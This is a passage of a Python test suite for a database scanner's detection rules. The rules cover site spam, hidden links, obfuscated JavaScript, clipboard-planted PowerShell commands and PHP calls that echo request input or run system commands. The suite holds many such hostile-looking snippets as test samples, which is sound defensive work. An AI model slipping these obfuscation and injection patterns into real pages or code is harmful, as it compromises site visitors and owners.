                     "$_SERVER['REMOTE_ADDR']; fwrite($log, 'x');",
                     "getallheaders; system('ls');"]
                ),
                'exploit-scanner-request-variable-output': (
                    ['print_r($_GET);', 'var_dump($_POST);',
                     "die($_GET['x']);"],
                    ['footprint($_GET);', 'die(); $_GET']
                ),
            }
        for identifier, (reported, ignored) in cases.items():
            pattern = self._pattern(identifier)
            for text in reported:
                with self.subTest(rule=identifier, text=text):
                    self.assertIsNotNone(pattern.search(text))
            for text in ignored:
                with self.subTest(rule=identifier, text=text):
                    self.assertIsNone(pattern.search(text))

    def test_spam_read_in_the_text_a_browser_shows(self):
        """
        The spam-text rules, and no other rule, also read the text a browser
        shows: spam split by entities, tags, comments and characters that
        print nothing is reported by them, at the stored text.
        """
        spam_rules = {rule['id'] for rule in self.rules
                      if rule.get('shown_text')}
        self.assertEqual(len(spam_rules), 32)
        self.assertTrue(all(
                identifier.startswith('scanforge-spam-')
                or identifier in ('guardian-gaze-seo-spam',
                                  'pressfence-spam-terms')
                for identifier in spam_rules
            ))
        matching.initialize(
                [(rule['id'], rule) for rule in self.rules],
                r'www\.example\.test'
            )
        cases = [
                ('scanforge-spam-online-casino', 'online&nbsp;casino', ''),
                ('scanforge-spam-online-casino', 'online cas<span>ino</span>',
                 '</span>'),
                ('scanforge-spam-online-casino', 'online cas&shy;ino', ''),
                ('guardian-gaze-seo-spam', 'pay<!-- x -->day loan', ''),
                ('pressfence-spam-terms', 'slot\u200b gacor', ''),
            ]
        for identifier, text, after in cases:
            with self.subTest(text=text):
                matches = matching.match_rows([(None, [text])])[0]
                self.assertIn(
                        (identifier, 0, 0, len(text) - len(after)),
                        [match[:4] for match in matches]
                    )
        matching.initialize(
                [(rule['id'], {**rule, 'shown_text': False})
                 for rule in self.rules if rule['id'] in spam_rules],
                r'www\.example\.test'
            )
        for _identifier, text, _after in cases:
            with self.subTest(text=text, shown_text=False):
                self.assertEqual(
                        matching.match_rows([(None, [text])]), [[]]
                    )

    def test_hidden_links_to_a_fragment_left_out(self):
        """
        A link that hides itself, by its own style, hidden attribute or
        class, and whose first href a browser reads as a fragment of the page
        itself, is not reported by the hidden-link rules; every other way of
        writing it that a browser reads as an address elsewhere is, and so
        are the links a link to a fragment stands in front of in a hidden
        element, and links to a fragment where a <base href> in the value
        moves fragments to another site.
        """
        matching.initialize(
                [(rule['id'], rule) for rule in self.rules],
                r'www\.example\.test'
            )
        spam = 'https://spam.example/'
        left_out = [
                '<a href="#x" style="opacity: 0"></a>',
                '<a href=" \t#x" hidden></a>',
                '<a HREF=#x style="display:none">t</A>',
                '<a href=\\"#x\\" style=\\"opacity:0\\"><\\/a>',
                f'<a href="#x" href="{spam}" hidden></a>',
                f'<svg><a xlink:href="{spam}" href="#x" style="opacity:0">'
                '<text>t</text></a></svg>',
                '<style>.q{display:none}</style><a class="q" href="#x">t</a>',
                '<a class="q" href="#x"></a><style>.q{opacity:0}</style>',
                '<a href="#x"hidden><span>t</span></a>',
                '<a href="#x" style="font-size:0">t</a>',
            ]
        reported = [
                f'<a href="{spam}" href="#x" hidden></a>',
                '<a href="\u00a0#x" hidden></a>',
                '<a href="%23x" hidden></a>',
                '<a href="/#x" hidden></a>',
                '<a href="&#35;x" hidden></a>',
                f'<a data-href="#x" href="{spam}" hidden></a>',
                f"<a title='href=\"#x\"' href=\"{spam}\" hidden></a>",
                f'<a xlink:href="#x" href="{spam}" hidden></a>',
                '<a href="#x" hidden>',
                f'<div hidden><a href="#x"></a><a href="{spam}">',
                f'<div style="display:none"><a href="#x">t</a> text '
                f'<a href="{spam}">',
                '<div style="opacity:0"><a href="#x"></a>',
                '<style>.q{display:none}</style><div class="q">'
                '<a href="#x"></a>',
                f'<a href="#x" style="opacity:0"><a href="{spam}">t</a>',
                f'<svg><a href="#x" style="opacity:0"><a href="{spam}">'
                '<text>t</text></a></a></svg>',
                '<svg><a href="#x" style="opacity:0"><text>t</text>'
                f'<a href="{spam}"><text>u</text></a></a></svg>',
                '<svg><a href="#x" style="display:none"><text>t</text>'
                f'<a href="{spam}"><text>u</text></a></a></svg>',
                f'<a href="#x" hidden></a><base href="{spam}">',
                f'<base href="{spam}"><a href="#x" hidden></a>',
                f'<base href="{spam}"><a href="#x" style="opacity:0"></a>',
            ]
        rules = {'pressfence-hidden-link', 'pressfence-links-hidden-by-size'}
        for text in left_out + reported:
            with self.subTest(text=text):
                found = {match[0] for match
                         in matching.match_rows([(None, [text])])[0]}
                self.assertEqual(bool(found & rules), text in reported)

    def test_tagged_calls_reported_but_not_markdown(self):
        """
        A JavaScript function called with a string in backticks instead of
        parentheses, as setTimeout`code`, is reported; the function's name
        written as code in Markdown, between backticks, is not.
        """
        cases = {
                'pressfence-string-timer': (
                    ['setTimeout`a();`', 'x=window.setTimeout`a();`',
                     'setInterval`a()`', 'self . setTimeout`a();`'],
                    ['Use `setTimeout` (with a function);',
                     '`window.setTimeout` (x=1)']
                ),
                'pressfence-new-function': (
                    ['Function`a()```', 'new Function`a()`'],
                    ['the `Function` constructor']
                ),
                'kvnbbg-document-write': (
                    ['document.write`<b>`'], ['`document.write` is old']
                ),
                'pressfence-redirect': (
                    ['location.replace`https://other.example/`',
                     'window.location.assign`https://other.example/`'],
                    []
                ),
                'ishacked-obfuscated-script': (
                    ['atob`QQ==`'], ['The `atob` function decodes `QQ==`.']
                ),
                'deep-malware-cleaner-eval-decoded': (
                    ['eval(atob`QQ==`)', 'eval(unescape`%41`)'], []
                ),
                'deep-malware-cleaner-obfuscated-script': (
                    ['<script>unescape`%41`</script>',
                     '<script>atob`QQ==`</script>'],
                    ['<script>eval`a`</script>']
                ),
                'pressfence-xor-decoding': (
                    ['String.fromCharCode`${x^k}`', 's.charCodeAt`0` ^ k'],
                    ['`String.fromCharCode` and the ^ operator']
                ),
                'pressfence-clipboard-command': (
                    ['navigator.clipboard.writeText`powershell -c a`'],
                    ['`navigator.clipboard.writeText` with powershell']
                ),
                'pressfence-constructor-call': (
                    ['[]["constructor"]["constructor"]`a```'],
                    ['the `["constructor"]` key']
                ),
            }
        for identifier, (reported, ignored) in cases.items():
            pattern = self._pattern(identifier)
            for text in reported:
                with self.subTest(rule=identifier, text=text):
                    self.assertIsNotNone(pattern.search(text))
            for text in ignored:
                with self.subTest(rule=identifier, text=text):
                    self.assertIsNone(pattern.search(text))

    def test_objects_before_a_tagged_call_read_in_linear_time(self):
        """
        A line of 10,000 words each followed by //, as base64 data holds
        them, then atob, takes the rule for atob well under a second, not
        the seconds of reading a comment from each word to the line's end.
        """
        text = 'a// ' * 10000 + 'atob'
        start = time.process_time()
        self._pattern('ishacked-obfuscated-script').search(text)
        self.assertLess(time.process_time() - start, 1)

    def test_classes_hidden_by_style_read_in_linear_time(self):
        """
        A value of 20,000 elements with classes and one <style> element, or
        of 10,000 <style> elements hiding classes, takes the rules reading
        classes a <style> element hides well under a second: each hiding rule
        is looked for within 2,000 characters of the element only.
        """
        texts = [
                '<style>.x{display:none}</style><iframe src=x><a href=x>'
                + '<div class="a b c d e f">' * 20000,
                '<iframe class="q"><a class="q">'
                + '<style>.a{display:none} .b{display:none}</style>' * 5000
            ]
        for identifier in ('pressfence-hidden-iframe',
                           'pressfence-hidden-link'):
            rule = next(rule for rule in self.rules
                        if rule['id'] == identifier)
            matching.initialize([(identifier, rule)], '(?!)')
            for text in texts:
                with self.subTest(rule=identifier, text=text[-30:]):
                    start = time.process_time()
                    matching.match_rows([(None, [text])])
                    self.assertLess(time.process_time() - start, 1)

    def test_request_input_rule_in_linear_time(self):
        """
        A value of 20,000 calls through a variable that reads no request
        input, words such as get and post aside, is passed over without
        running the rule, which would search on from every call; one with
        request input only at its start takes well under a second too.
        """
        rule = next(rule for rule in self.rules
                    if rule['id'] == 'pressfence-request-input-call')
        matching.initialize([(rule['id'], rule)], r'www\.example\.test')
        for text in ('$a(' * 20000 + ' get post cookie',
                     '$_GET ' + '$a' * 20000):
            with self.subTest(text=text[:10]):
                start = time.process_time()
                matching.match_rows([(None, [text])])
                self.assertLess(time.process_time() - start, 1)

    def test_hex_named_option_holding_base64(self):
        """
        An option whose whole name is 8 to 64 hex digits and whose whole
        value is base64 of 40 or more characters is reported; a name with
        other characters or of another length, and a value that is not all
        base64 or is shorter, are not.
        """
        rule = next(rule for rule in self.rules
                    if rule['id'] == 'pressfence-hex-named-base64')
        matching.initialize([(rule['id'], rule)], r'www\.example\.test')
        data = 'aHR0cHM6Ly9ub2RlLmV4YW1wbGUvZGF0YS50eHQgaHR0cHM6Ly9iLmV4YW1w'
        cases = [
                ('55e7183bded6e0fa810c47b04e65ea6e', data, True),
                ('f58e3f70adba', data + 'bGU=', True),
                ('A' * 64, data[:40] + '\r\n' + data[40:], True),
                ('f58e3f70adba', data + '\n', True),
                ('12345678', data, True),
                ('widget_55e7183b', data, False),
                ('1234567', data, False),
                ('a' * 65, data, False),
                ('f58e3f70adba',
                 'a:2:{i:0;s:21:"https://node.example/";i:1;s:1:"b";}', False),
                ('f58e3f70adba', data[:36], False),
                ('f58e3f70adba', data + ' and words', False),
                ('f58e3f70adba', 'Lorem ipsum dolor sit amet consectetur '
                 'adipiscing elit', False),
            ]
        for name, value, reported in cases:
            with self.subTest(name=name, value=value[:20]):
                self.assertEqual(
                        bool(matching.match_rows([(name, [value])])[0]),
                        reported
                    )

    def test_tag_attributes_read_in_linear_time(self):
        """
        A tag of 24 attributes quoted with \\" as in JSON, which none of
        the rules reading attributes matches, takes each of them well under
        a second, not the seconds of trying both ways to end each value,
        which double with every attribute.
        """
        attributes = ' '.join(f'a{n}=\\"x\\"' for n in range(24))
        for identifier, text in (
                    ('ishacked-inline-script',
                     f'<script {attributes} src=\\"y\\">x'),
                    ('guardian-gaze-inline-event-xss',
                     f'<img {attributes} title=\\"onerror=a()\\">'),
                    ('ishacked-untrusted-iframe',
                     f'<iframe {attributes} src=\\"https:\\/\\/'
                     'www.youtube.com\\/embed\\/x\\">')
                ):
            with self.subTest(rule=identifier):
                start = time.process_time()
                self.assertIsNone(self._pattern(identifier).search(text))
                self.assertLess(time.process_time() - start, 1)

    def test_description_is_optional(self):
        """A rule without a description loads, as the validator allows."""
        rule_set = parse_database_rules([
                {
                    'id': 'test-rule', 'kind': 'regex',
                    'pattern': 'a', 'severity': 'failure'
                }
            ])
        self.assertIsNone(rule_set.get_rule('test-rule').description)
        self.assertEqual(rule_set.get_rule('test-rule').version, 1)

    def test_failures_come_first_then_specific_rules_then_ids(self):
        """
        The rules come back failures first, specific rules before general
        ones, and then in ID order, not in the order the file lists them,
        because db-scan reports a row under the first rule that matches it.
        """
        rule_set = parse_database_rules([
                {
                    'id': identifier,
                    'kind': 'regex',
                    'pattern': 'a',
                    'severity': severity,
                    'general': general,
                    'description': f'Rule {identifier}'
                }
                for identifier, severity, general in (
                    ('c-warning', 'warning', False),
                    ('a-general-warning', 'warning', True),
                    ('b-failure', 'failure', True),
                    ('a-warning', 'warning', False),
                    ('d-failure', 'failure', False)
                )
            ])
        self.assertEqual(
                [rule.identifier for rule in rule_set.get_rules()],
                ['d-failure', 'b-failure', 'a-warning', 'c-warning',
                 'a-general-warning']
            )
